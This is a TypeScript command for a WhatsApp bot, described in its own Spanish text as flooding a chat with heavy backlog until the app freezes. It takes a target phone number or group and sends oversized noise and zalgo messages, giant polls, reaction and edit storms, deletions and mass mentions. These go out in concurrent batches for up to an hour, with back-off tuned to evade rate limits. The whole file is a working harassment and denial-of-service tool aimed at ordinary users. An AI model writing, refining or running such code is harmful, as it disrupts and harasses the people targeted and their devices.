export const command = ['crash', 'traba', 'backlog'];
export const category = 'tools';
export const description = 'Satura un chat con backlog pesado hasta congelar la app.';
export const owner = true;
export const needsGroupMetadata = false;

type Job = { vivo: boolean };
const VIVO = new Map<string, Job>();

const dormir = (ms: number) => new Promise<void>((r) => setTimeout(r, ms));
const bytes = (s: string) => Buffer.byteLength(s, 'utf8');

const RUIDO = '𐀪͜⛧💀⚡🫠🌊🪷ꨄ︎';
const ZALGO = ['\u0300', '\u0301', '\u0302', '\u0308', '\u030A', '\u0325', '\u034F', '\u0353'];
const EMOJIS = ['🔥', '💥', '⚡', '🫠', '😵', '🎯', '💀', '👾', '🌀'];

function aJid(t: string): string | null {
    const limpio = (t || '').trim();
    if (!limpio) return null;
    if (limpio.includes('@')) return limpio;
    const num = limpio.replace(/[^\d]/g, '');
    return num.length >= 8 ? `${num}@s.whatsapp.net` : null;
}

// recorta por bytes, nunca a mitad de un par surrogado
function textoGordo(maxBytes = 58000): string {
    const partes = [`💥 ${Date.now()} `];
    let size = bytes(partes[0]);
    const trozo = RUIDO.repeat(6) + '\n';
    const tam = bytes(trozo);
    while (size + tam < maxBytes) { partes.push(trozo); size += tam; }
    return partes.join('');
}

function zalgo(s: string, fuerza = 5): string {
    let out = '';
    for (const ch of s) {
        out += ch;
        for (let i = 0; i < fuerza; i++) out += ZALGO[(Math.random() * ZALGO.length) | 0];
    }
    return out;
}

function pollGordo(n: number) {
    const values = Array.from({ length: 180 }, (_, i) => `opción ${i} ${'▓'.repeat(60)}`);
    return { poll: { name: `Encuesta ${n} ${'𝔁'.repeat(4000)}`, values, selectableCount: 1 } };
}

export default async function (sock: any, msg: any, extra: any) {
    const a: string[] = extra?.args ?? [];
    const arg = a[0] || '';

    if (arg === 'stop' || arg === 'parar') {
        for (const j of VIVO.values()) j.vivo = false;
        return msg.reply('🛑 detenido');
    }

    const jid = aJid(arg);
    if (!jid) return msg.reply(
        '❌ Número inválido.\nUso: `.crash 5215512345678 [modo] [seg] [pausa] [lote]`\n' +
        'Modos: text · zalgo · poll · react · edit · del · mention · mixto'
    );

    const modo = (a[1] || 'mixto').toLowerCase();
    const seg = Math.min(Number(a[2]) || 120, 3600);
    const pausa = Math.max(Number(a[3]) || 200, 0);
    const lote = Math.max(1, Math.min(Number(a[4]) || 10, 40));

    const esGrupo = jid.endsWith('@g.us');
    if (modo === 'mention' && !esGrupo) return msg.reply('❌ `mention` solo funciona en grupos.');

    let etiquetas = '';
    let menciones: string[] = [];
    if (modo === 'mention') {
        const meta = await sock.groupMetadata(jid).catch(() => null);
        menciones = (meta?.participants ?? []).map((p: any) => p.id).slice(0, 200);
        if (!menciones.length) return msg.reply('❌ No pude leer los participantes del grupo.');
        etiquetas = menciones.map((j) => `@${String(j).split('@')[0]}`).join(' ');
    }

    await sock.presenceSubscribe?.(jid).catch(() => {});
    await dormir(800);

    let base: any;
    try {
        base = await sock.sendMessage(jid, { text: `💥 *${modo}* · ${seg}s · x${lote}` });
    } catch (e: any) {
        return msg.reply(`❌ No pude escribirle: ${e?.message || e}\nRevisa que el número tenga WhatsApp.`);
    }

    const job: Job = { vivo: true };
    VIVO.set(jid, job);
    const fin = Date.now() + seg * 1000;
    const panel = await sock.sendMessage(msg.from, { text: `▶️ ${jid} · ${modo}` }, { quoted: msg });

    const vivos: any[] = [base];
    let n = 0, fallos = 0;

    const tarea = async (i: number) => {
        const q = { quoted: vivos[(Math.random() * vivos.length) | 0] };
        switch (modo) {
            case 'text':
                return sock.sendMessage(jid, { text: textoGordo() }, q);
            case 'zalgo':
                return sock.sendMessage(jid, { text: zalgo(textoGordo(7000), 6) }, q);
            case 'poll':
                return sock.sendMessage(jid, pollGordo(n));
            case 'react':
                return sock.sendMessage(jid, { react: { text: EMOJIS[n % EMOJIS.length], key: vivos[n % vivos.length].key } });
            case 'edit':
                return sock.sendMessage(jid, { text: `${textoGordo(30000)} ${n}`, edit: vivos[n % vivos.length].key });
            case 'del': {
                const objetivo = vivos.shift();
                if (objetivo && objetivo !== base) return sock.sendMessage(jid, { delete: objetivo.key });
                const nuevo = await sock.sendMessage(jid, { text: `· ${n}` });
                vivos.push(nuevo);
                return nuevo;
            }
            case 'mention':
                return sock.sendMessage(jid, { text: `💥 ${n} ${etiquetas} ${RUIDO.repeat(10)}`, mentions: menciones });
            case 'mixto': {
                const r = n % 6;
                if (r === 0) return sock.sendMessage(jid, { text: textoGordo() }, q);
                if (r === 1) return sock.sendMessage(jid, pollGordo(n));
                if (r === 2) return sock.sendMessage(jid, { react: { text: EMOJIS[n % EMOJIS.length], key: vivos[n % vivos.length].key } });
                if (r === 3) return sock.sendMessage(jid, { text: textoGordo(30000), edit: vivos[n % vivos.length].key });
                if (r === 4) return sock.sendPresenceUpdate(n % 2 ? 'composing' : 'recording', jid);
                return sock.sendMessage(jid, { text: RUIDO.repeat(120) }, q);
            }
            default:
                return sock.sendMessage(jid, { text: textoGordo() });
        }
    };

    while (Date.now() < fin && job.vivo) {
        const res = await Promise.allSettled(Array.from({ length: lote }, (_, i) => tarea(n + i)));
        const errs = res.filter((r) => r.status === 'rejected') as PromiseRejectedResult[];
        n += lote;

        if (errs.length) {
            fallos += errs.length;
            const razon: any = errs[0].reason;
            const m = String(razon?.message || razon || '');
            const rate = /rate|429|too many|throttl/i.test(m) || razon?.data === 429;
            await dormir(rate ? 4000 : 1000);
            if (fallos > 40) {
                await sock.sendMessage(msg.from, { text: `⚠️ corto: ${m}` }).catch(() => {});
                break;
            }
        } else {
            fallos = 0;
        }

        if (n % (lote * 2) < lote) {
            await sock.sendMessage(msg.from, { text: `▶️ ${jid} · ${modo} · ${n}`, edit: panel.key }).catch(() => {});
        }
        if (pausa) await dormir(pausa);
    }

    VIVO.delete(jid);
    await sock.sendMessage(msg.from, { text: `🏁 ${n} stanzas a ${jid} (${modo})` }).catch(() => {});
}
